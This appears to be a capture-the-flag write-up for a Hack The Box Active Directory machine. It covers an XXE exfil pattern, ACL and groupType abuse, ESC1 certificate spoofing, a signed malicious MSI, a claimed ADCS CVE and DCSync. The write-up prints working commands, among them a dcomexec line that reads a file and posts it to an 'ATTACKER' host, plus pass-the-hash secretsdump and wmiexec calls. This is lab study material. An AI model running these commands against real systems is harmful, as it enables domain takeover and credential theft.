**Status:** ✅ Fully owned (user + root).
**Flags:**
- `user.txt` = `HTB{user_flag_redacted}`
- `root.txt` = `HTB{root_flag_redacted}`

**One-line chain:** SSRF-free hire → LDAP description leak → MDT Monitor stored XXE → svc_deploy creds → AD ACL chain (AddSelf / groupType abuse) → DCOM user shell → code-signing certs (ESC1 via computer account) → signed MSI in the portal → **Certighost (CVE-2026-54121) → DC impersonation → DCSync → root**.

---

## 1. Recon

- DC `dc.scaffold.htb` (SCAFFOLD.HTB), Windows Server 2022.
- Ports: 53/80/88/135/139/389/443/445/464/593/636/3268/3269/5985/9389/**9800/9801** (MDT Monitor), 52951 (MSSQL SQLEXPRESS), high RPC.
- Starter creds (machine description): **`j.harris : [REDACTED]`**
- No lockout (`lockoutThreshold = 0`).

## 2. Foothold: LDAP leaks + MDT Monitor XXE

1. **LDAP (as j.harris)**: m.carter's `description` leaked `Temp reset: [REDACTED]` (account disabled + quarantined).
2. **Ports 9800/9801 = Microsoft Deployment Toolkit Monitor** (WCF event API + OData data API):
   - `GET /MDTMonitorEvent/PostEvent?...` registers a deployment (anonymous!), `GET /MDTMonitorData/Computers` gives IDs.
   - `MERGE /MDTMonitorData/Computers(<id>)` writes `Settings`; `GET /MDTMonitorEvent/GetSettings?uniqueID=…` **parses it with .NET XmlDocument (pre-4.5.2) → OOB XXE as `svc_mdtmonitor`** (service runs as that account).
   - DTD-based exfil: `<!ENTITY % file SYSTEM "file:///<path>">` + `%eval;%exfil;` posting to our listener.
3. **Stolen from `Y:\DeploymentShare\Control`**:
   - `CustomSettings.ini` → **`svc_deploy : [REDACTED]`** (UserPassword field has the stale `[REDACTED]`)
   - `Bootstrap.ini` → `svc_mdt : [REDACTED]` (stale)

## 3. AD ACL chain to a user shell

- **Credential reuse**: `r.wilson : [REDACTED]` (same as svc_deploy — "spray the leaked password").
- Edges (BloodHound/dacledit):
  - `r.wilson —AddSelf→ Helpdesk operator`; Helpdesk operator —WriteProperties→ **m.carter**.
  - `Identity_Operations (svc_deploy) —WriteProperty groupType→ IT`; `IT —AddSelf→ Endpoint Remote Management`.
- Steps (order matters — **re-bind after group changes**: LDAP evaluates ACLs against the bind-time token!):
  1. r.wilson joins `Helpdesk operator`; **new bind** → enable m.carter (`userAccountControl = 66048`).
  2. Quarantine bypass: the domain-root GPO sets `SeDenyNetworkLogonRight = Quarantined_Accounts` (m.carter ∈ it).
     svc_deploy can write the group's **groupType** → flip security → **distribution** (0x80000008 → 8):
     the SID leaves members' tokens, so the deny no longer applies. (Also verified: m.carter got `0x569 LOGON_TYPE_NOT_GRANTED` before the flip.)
  3. svc_deploy flips `IT` → security-enabled (`-2147483646`), then m.carter (`IT` member) AddSelf → `Endpoint Remote Management`.
- **user.txt** via DCOM **MMC20.Application** as m.carter (default LaunchPermission = Everyone; the ERM group is what the box story expects):
  ```
  dcomexec.py -nooutput -object MMC20 'scaffold.htb/m.carter:[REDACTED]@DC' \
    'cmd /Q /c type C:\Users\m.carter\Desktop\user.txt | curl.exe -s -X POST --data-binary @- http://ATTACKER/out'
  ```
  Output capture notes: `-nooutput` is mandatory for non-admins (default path wraps in `1> \\127.0.0.1\C$…` which fails), and exfil via `curl.exe` POST works great.

## 4. Packaging pipeline: certs, ESC1, signed MSI, portal

- **`C:\Dev\DevCerts\InternalCodeSigning_0{1,2}.pfx`** (readable as m.carter) → cracked with rockyou: password **`[CERT_PASSWORD_REDACTED]`** → certs for **d.cooper** and **t.walker** (Client Auth + Code Signing EKUs).
- **d.cooper PKINIT** (faketime +7h for clock skew) → NT hash `[NT_HASH_REDACTED]`; d.cooper = `Package_Developers` (portal uploader) + Remote Management Users.
- **Portal** `portal.scaffold.htb` ("Scaffold MSI Portal", source at `C:\Dev\Build\ScaffoldPortal`):
  - Roles: Developers=`Package_Developers`, Validators=`Package_Validators`, Admins=`Deployment_Admins`.
  - **TrustedCert rule**: MSI must be signed with **Subject ⊇ "CN=Package_Developers"** and **Issuer ⊇ "scaffold-DC-CA"** — "trusts the signature without asking who it was issued to".
  - Workflow: Upload (Dev) → Approve (Validator) → Queue (Admin) → **Deploy-Engine.ps1 (SYSTEM)** verifies metadata vs `RepositoryApps` (ProductCode list) then installs.
- **ESC1 via a computer account**: d.cooper has **CreateChild on `OU=Dev_Machines`** → created **`DEVNODE31$`** → enrolled the **`PackagingCodeSigning`** template (EnrolleeSuppliesSubject, enroll = Domain Computers) with **subject `CN=Package_Developers`** → `devnode31.pfx` (Code Signing EKU).
- Built a payload MSI (msitools `msibuild`; CustomAction `cmd.exe /c …` reading `Administrator\Desktop\root.txt` + POSTing it) and **Authenticode-signed it** with `devnode31.pfx` (osslsigncode). Uploaded via the portal as d.cooper (package #9 — Signed ✓, hash ✓, subject CN=Package_Developers ✓).

## 5. ROOT — Certighost (CVE-2026-54121) → DC impersonation → DCSync

The portal approval step needs a Validator/Admin identity — skipping it entirely: **Certighost**.

- **CVE-2026-54121** = ADCS "chase" fallback abuse: a cert request may include `cdc` (client-DC host) + `rmd` (remote domain) attributes; the unpatched CA dials the attacker-named host for directory lookups and **issues a certificate carrying the chosen identity — e.g., the DC's**.
- Requires a computer account (the chase only fires for computer principals) — we had `DEVNODE31$`.
- PoC `aniqfakhrul/CVE-2026-54121` (rogue LDAP:389 + rogue SMB/LSA:445 on the attacker; needs root locally):
  ```
  sudo env LD_PRELOAD=libfaketime.so.1 FAKETIME="+7h" python3 certighost.py \
    -d scaffold.htb -u svc_deploy -p '[REDACTED]' --dc-ip 10.129.246.248 \
    --listener <tun0-ip> --ca scaffold-DC-CA --template Machine \
    --computer-name 'DEVNODE31$' --computer-pass 'DevNode#2026!' --target-san 'DC$'
  ```
  → `CR_DISP_ISSUED` → `dc.pfx` (cert for **DC$**) → PKINIT → `dc.ccache` + **DC$ NT hash `[NT_HASH_REDACTED]`**.
- **DCSync** (NTLM PTH — Kerberos SMB fails on IP hosts, no `CIFS/<ip>` SPN):
  ```
  secretsdump.py -hashes :[NT_HASH_REDACTED] -just-dc-ntlm 'scaffold.htb/DC$@10.129.246.248'
  → Administrator: [NT_HASH_REDACTED]
  ```
- `wmiexec.py -hashes :[NT_HASH_REDACTED] Administrator@10.129.246.248` → **`root.txt` = `HTB{root_flag_redacted}`** 🏁

## 6. Lessons learned

1. **LDAP ACLs use the token from bind time** — after AddSelf/group changes, reconnect before the next write.
2. **groupType abuse works both ways**: flipping a group to security-enabled grants its ACEs; flipping a *quarantine* group to distribution silently disables every denial that referenced it (incl. GPO user-rights).
3. **dcomexec `-nooutput`** for non-admin DCOM exec; capture output with `curl.exe` to a listener.
4. Clock skew is real: carry `libfaketime` (+7h here) for every Kerberos step; NTLM PTH avoids SPN/DNS issues entirely.
5. **"Trusted publisher" checks that only string-match Subject/Issuer are bypassable with an ESC1-spoofed code-signing cert** (subject can be set to anything the requirement expects).
6. When the intended workflow dead-ends (validator role unobtainable), the box's own CVE class (Certighost) collapses the whole domain — always check ADCS patch state (July 2026 updates missing here).

---
*Artifacts: `~/htb/10.129.246.248/` — `exploits/` (certighost.py, build_msi.sh, mdt_sweep.py, upload_msi.py, winrm_pth.py) and `loot/` (flags, domain hashes, creds ledger, certs, signed MSI, BloodHound + LDAP dumps).*
